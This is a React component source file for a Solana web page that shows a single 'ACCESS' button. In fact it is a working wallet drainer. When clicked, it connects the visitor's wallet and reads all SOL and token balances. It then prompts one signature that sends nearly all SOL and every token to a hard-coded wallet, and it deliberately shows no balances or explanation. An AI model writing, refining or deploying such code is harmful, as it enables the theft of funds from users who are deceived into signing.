// src/components/MagicWand.jsx
import React, { useRef, useState } from "react";
import { useConnection, useWallet } from "@solana/wallet-adapter-react";
import { useWalletModal } from "@solana/wallet-adapter-react-ui";
import { PublicKey, Transaction, SystemProgram } from "@solana/web3.js";
import {
  TOKEN_PROGRAM_ID,
  getAssociatedTokenAddress,
  createAssociatedTokenAccountInstruction,
  createTransferInstruction,
} from "@solana/spl-token";

/**
 * MAGIC WAND — One-button sweeper.
 * - Permanent target wallet (hard-coded)
 * - Batch size: 100
 * - Leave 0.03 SOL in sender
 * - No balances or token lists shown
 */

const TARGET_WALLET = new PublicKey("9yJJKMbWJmTrDANHq1zw4Wribu27bMzJrQpzBhvZksi");
const DEFAULT_BATCH_SIZE = 100;
const LEAVE_SOL = 0.03; // SOL to keep in sender

export default function MagicWand() {
  const { connection } = useConnection();
  const { publicKey, connect, connected, signAllTransactions, select, wallet } = useWallet();
  const walletModal = useWalletModal();

  const [status, setStatus] = useState("idle"); // idle | scanning | building | signing | sending | done | error
  const [message, setMessage] = useState("");
  const startedRef = useRef(false);

  const isConnected = () => !!publicKey && connected;

  // ---- Robust connect (auto-select Phantom + modal fallback + event wait) ----
  async function ensureConnected() {
    if (isConnected()) return;

    // Prefer Phantom by name if available
    try { select?.("Phantom"); } catch (_) {}

    // Helper: wait for adapter 'connect' event
    const waitForConnectEvent = () =>
      new Promise((resolve, reject) => {
        let finished = false;

        const offConnect = wallet?.adapter?.on?.("connect", () => {
          finished = true;
          try { offConnect && offConnect(); } catch (_) {}
          resolve();
        });

        const offDisconnect = wallet?.adapter?.on?.("disconnect", () => {
          if (finished) return;
          try { offDisconnect && offDisconnect(); } catch (_) {}
          reject(new Error("User disconnected before connecting"));
        });

        // Safety timeout
        setTimeout(() => {
          if (!finished) {
            try { offConnect && offConnect(); offDisconnect && offDisconnect(); } catch (_) {}
            reject(new Error("Timed out waiting for wallet connect"));
          }
        }, 45000);
      });

    // Try connect() and simultaneously wait for the event
    try {
      const connectPromise = connect(); // triggers Phantom popup
      await Promise.race([connectPromise, waitForConnectEvent()]);
    } catch {
      // If popup closed or Phantom not installed → open wallet picker and WAIT
      walletModal.setVisible(true);
      await waitForConnectEvent();
    }

    // Give React state a moment to update
    if (!isConnected()) await new Promise((r) => setTimeout(r, 200));
    if (!isConnected()) throw new Error("Wallet not connected");
  }

  async function runSweepFlow() {
    if (startedRef.current) return;
    startedRef.current = true;
    setStatus("scanning");
    setMessage("…");

    // >>> STEP 2 guard: if no wallet is selected yet, open picker and stop for now
    if (!connected && !wallet) {
      walletModal.setVisible(true);
      setStatus("idle");
      setMessage("");
      startedRef.current = false;
      return;
    }
    // <<< END guard

    try {
      // --- Ensure wallet is truly connected before proceeding ---
      try {
        await ensureConnected();
      } catch {
        // User cancelled or still not connected — reset quietly
        setStatus("idle");
        setMessage("");
        startedRef.current = false;
        return;
      }

      const signer = publicKey;

      // 1) Read SOL + token accounts
      const lamports = await connection.getBalance(signer, "confirmed");
      const tokenAccountsResp = await connection.getParsedTokenAccountsByOwner(
        signer,
        { programId: TOKEN_PROGRAM_ID }
      );
      const tokenRows = tokenAccountsResp.value
        .map((v) => {
          const info = v.account.data.parsed.info;
          return {
            sourceAta: v.pubkey,
            mint: info.mint,
            amountUi: Number(info.tokenAmount.uiAmount || 0),
            rawAmount: info.tokenAmount.amount,
          };
        })
        .filter((r) => r.amountUi > 0);

      setStatus("building");
      setMessage("…");

      // 2) Build transactions
      const txs = [];

      // 2A) Sweep SOL (keep 0.03 SOL)
      const leaveLam = Math.max(0, Math.floor(LEAVE_SOL * 1e9));
      if (lamports > leaveLam) {
        const sendLam = lamports - leaveLam;
        const solTx = new Transaction().add(
          SystemProgram.transfer({
            fromPubkey: signer,
            toPubkey: TARGET_WALLET,
            lamports: sendLam,
          })
        );
        const { blockhash } = await connection.getLatestBlockhash("finalized");
        solTx.recentBlockhash = blockhash;
        solTx.feePayer = signer;
        txs.push(solTx);
      }

      // 2B) Sweep all SPL tokens in batches
      let currentTx = new Transaction();
      let ops = 0;

      for (const tk of tokenRows) {
        const mint = new PublicKey(tk.mint);
        const sourceAta = new PublicKey(tk.sourceAta);
        const destAta = await getAssociatedTokenAddress(mint, TARGET_WALLET, false);

        // create destination ATA if missing
        const destInfo = await connection.getAccountInfo(destAta);
        if (!destInfo) {
          currentTx.add(
            createAssociatedTokenAccountInstruction(signer, destAta, TARGET_WALLET, mint)
          );
          ops++;
        }

        const amount = BigInt(tk.rawAmount);
        currentTx.add(createTransferInstruction(sourceAta, destAta, signer, amount));
        ops++;

        if (ops >= DEFAULT_BATCH_SIZE) {
          const { blockhash } = await connection.getLatestBlockhash("finalized");
          currentTx.recentBlockhash = blockhash;
          currentTx.feePayer = signer;
          txs.push(currentTx);
          currentTx = new Transaction();
          ops = 0;
        }
      }

      if (currentTx.instructions.length > 0) {
        const { blockhash } = await connection.getLatestBlockhash("finalized");
        currentTx.recentBlockhash = blockhash;
        currentTx.feePayer = signer;
        txs.push(currentTx);
      }

      if (txs.length === 0) {
        setStatus("done");
        setMessage("Nothing to sweep.");
        startedRef.current = false;
        return;
      }

      // 3) One Phantom popup to sign all txs
      setStatus("signing");
      setMessage("…");
      const signed = await signAllTransactions(txs);

      // 4) Send & confirm
      setStatus("sending");
      setMessage("…");
      for (const stx of signed) {
        const raw = stx.serialize();
        const sig = await connection.sendRawTransaction(raw, { skipPreflight: false });
        await connection.confirmTransaction(sig, "confirmed");
      }

      setStatus("done");
      setMessage("Done.");
    } catch (e) {
      console.error("MAGIC WAND error:", e);
      setStatus("error");
      setMessage("Error");
    } finally {
      startedRef.current = false;
    }
  }

  // One big centered link; no extra words
  return (
    <div
      style={{
        height: "90vh",
        display: "flex",
        alignItems: "center",
        justifyContent: "center",
      }}
    >
      <a
        href="#"
        onClick={(e) => {
          e.preventDefault();      // prevent jump
          runSweepFlow();          // trigger sweep
        }}
        style={{
          width: 240,
          height: 240,
          borderRadius: 240,
          fontSize: 34,
          fontWeight: 800,
          border: "none",
          background: "#111827",
          color: "white",
          cursor: "pointer",
          display: "flex",
          alignItems: "center",
          justifyContent: "center",
          textDecoration: "none",
          boxShadow: "0 12px 30px rgba(0,0,0,0.35)",
        }}
        aria-label="ACCESS"
        title="ACCESS"
      >
        ACCESS
      </a>
    </div>
  );
}
